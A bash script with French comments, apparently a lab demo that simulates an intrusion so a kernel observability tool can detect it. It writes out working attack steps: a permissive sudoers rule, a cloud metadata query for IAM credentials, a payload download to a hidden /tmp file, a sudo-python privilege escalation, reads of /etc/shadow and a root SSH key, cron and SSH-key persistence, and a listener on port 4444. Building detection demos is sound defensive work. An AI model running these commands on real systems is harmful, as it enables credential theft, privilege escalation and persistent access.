# Execute en root SUR LA CIBLE (via on-target.sh). DEMO 5 : intrusion simulee, observee par kernel-obs.
# Un attaquant a pris pied dans le compte "webapp" (appli web compromise) et deroule une attaque classique.
# Tout est nettoye a la fin. Les reperes START/END bornent la fenetre analysee cote backend.
set -u
id webapp >/dev/null 2>&1 || useradd -m -u 2002 -s /bin/bash webapp
[ "$(id -u webapp)" = 2002 ] || usermod -u 2002 webapp   # uid fixe : les regles SQL le ciblent
# Mauvaise configuration sudo "historique" (preparee avant la fenetre d'observation)
echo 'webapp ALL=(root) NOPASSWD: /usr/bin/python3' > /etc/sudoers.d/90-webapp-legacy; chmod 440 /etc/sudoers.d/90-webapp-legacy
mkdir -p /root/.ssh; [ -f /root/.ssh/id_rsa ] || { echo "-----BEGIN OPENSSH PRIVATE KEY----- (cle factice du lab)" > /root/.ssh/id_rsa; chmod 600 /root/.ssh/id_rsa; }
sleep 6
echo "START $(date +%s.%N)"
W() { runuser -u webapp -- bash -c "$1"; }

echo "[1] Reconnaissance (webapp)"
W 'id; uname -a; cat /etc/passwd >/dev/null; ps aux >/dev/null; ls /home' >/dev/null 2>&1
sleep 2
echo "[2] Decouverte cloud : interrogation du service de metadonnees (vol de jetons IAM)"
W 'curl -s -m 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/ >/dev/null' 2>&1
sleep 2
echo "[3] Command & Control : resolution DNS + telechargement d'une charge"
W 'getent hosts example.org >/dev/null; curl -s -m 5 -o /tmp/.cache-upd http://example.org/' 2>&1
sleep 2
echo "[4] Elevation de privileges via la regle sudo trop permissive"
W 'sudo -n /usr/bin/python3 -c "import os; os.setuid(0); os.system(\"id > /dev/null\")"' 2>&1
sleep 2
echo "[5] Vol d'identifiants (root)"
head -c 1 /etc/shadow >/dev/null; cat /root/.ssh/id_rsa >/dev/null
sleep 2
echo "[6] Persistance : tache cron + cle SSH"
echo '*/5 * * * * root /tmp/.cache-upd' > /etc/cron.d/sys-update
echo 'ssh-ed25519 AAAAC3NzaLAB attacker@c2' >> /root/.ssh/authorized_keys
sleep 2
echo "[7] Porte derobee : service en ecoute sur 4444"
timeout 6 python3 -m http.server 4444 --bind 0.0.0.0 >/dev/null 2>&1 &
sleep 2; curl -s -m 2 -o /dev/null http://127.0.0.1:4444/; sleep 4
echo "[8] Evasion : namespace utilisateur (preparation d'evasion de conteneur)"
unshare -U true 2>&1
sleep 2
echo "END $(date +%s.%N)"

# Nettoyage
rm -f /etc/cron.d/sys-update /tmp/.cache-upd /etc/sudoers.d/90-webapp-legacy
sed -i '/attacker@c2/d' /root/.ssh/authorized_keys
